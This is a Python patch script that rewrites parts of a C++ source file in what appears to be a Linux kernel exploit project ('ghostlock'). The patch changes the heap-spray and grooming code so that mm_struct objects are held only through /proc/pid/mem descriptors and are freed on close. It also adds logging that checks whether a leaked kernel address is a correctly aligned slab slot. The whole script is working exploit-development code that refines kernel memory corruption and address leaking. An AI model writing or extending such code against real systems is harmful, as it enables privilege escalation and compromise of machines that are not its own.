"""Adopt the popsicle ctx semantics: every mm holder is created as
clone -> open(/proc/pid/mem) -> kill, so the mm is referenced only by the memfd
and close(memfd) really frees it.  Also log whether the leaked address is
object-aligned inside its slab, which is the validation the port performs."""
import io

P = r"ghostlock-app\src\core\support\util.cpp"
s = io.open(P, encoding="utf-8").read()

OLD = """        int32_t cpu_count = static_cast<int32_t>(sysconf(_SC_NPROCESSORS_ONLN));"""
NEW = """        /* The mm has to be referenced only by the /proc/pid/mem fd: a live
         * (paused) child keeps its own reference, so close(memfd) would not free
         * it and the block never returns to the allocator.  The popsicle port
         * uses clone -> open -> kill for every holder; do the same here. */
        for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
            if (prepare_ctx.childs[i] > 0) {
                kill_child(prepare_ctx.childs[i]);
                prepare_ctx.childs[i] = 0;
            }
        }
        for (size_t i = 0; i < spray_ctx.childs.size(); i++) {
            if (spray_ctx.childs[i] > 0) {
                kill_child(spray_ctx.childs[i]);
                spray_ctx.childs[i] = 0;
            }
        }
        int32_t cpu_count = static_cast<int32_t>(sysconf(_SC_NPROCESSORS_ONLN));"""
assert OLD in s, "cpu_count anchor missing"
s = s.replace(OLD, NEW, 1)

OLD2 = """        uintptr_t base = leaked & ~(kernel::ORDER3_SIZE - 1);"""
NEW2 = """        uintptr_t base = leaked & ~(kernel::ORDER3_SIZE - 1);
        {
            /* The port rejects a leak that is not an object-aligned mm_struct
             * slot inside its own slab; log it so a bogus leak is visible. */
            const uintptr_t slab_off = leaked - base;
            const size_t mm_sz =
                    session::g_exploit_session.profile.mm_struct_stride(kernel::MM_STRUCT_SZ);
            const size_t slot = mm_sz ? static_cast<size_t>(slab_off / mm_sz) : 0;
            pr_info("leak check: base=%#zx off=%#zx slot=%zu/%zu aligned=%d\\n",
                    static_cast<size_t>(base), static_cast<size_t>(slab_off), slot,
                    static_cast<size_t>(mm_objs_per_slab),
                    (mm_sz != 0 && slab_off % mm_sz == 0) ? 1 : 0);
        }"""
assert OLD2 in s, "base anchor missing"
s = s.replace(OLD2, NEW2, 1)

OLD3 = """        for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
            if (prepare_ctx.memfds[i] >= 0) {
                SYSCHK(close(prepare_ctx.memfds[i]));
                prepare_ctx.memfds[i] = -1;
            }
            if (prepare_ctx.childs[i] > 0) kill_child(prepare_ctx.childs[i]);
        }"""
NEW3 = """        for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
            if (prepare_ctx.memfds[i] >= 0) {
                SYSCHK(close(prepare_ctx.memfds[i]));
                prepare_ctx.memfds[i] = -1;
            }
            if (prepare_ctx.childs[i] > 0) {
                kill_child(prepare_ctx.childs[i]);
                prepare_ctx.childs[i] = 0;
            }
        }"""
assert OLD3 in s, "prepare close anchor missing"
s = s.replace(OLD3, NEW3, 1)

io.open(P, "w", encoding="utf-8", newline="\n").write(s)
print("patched")
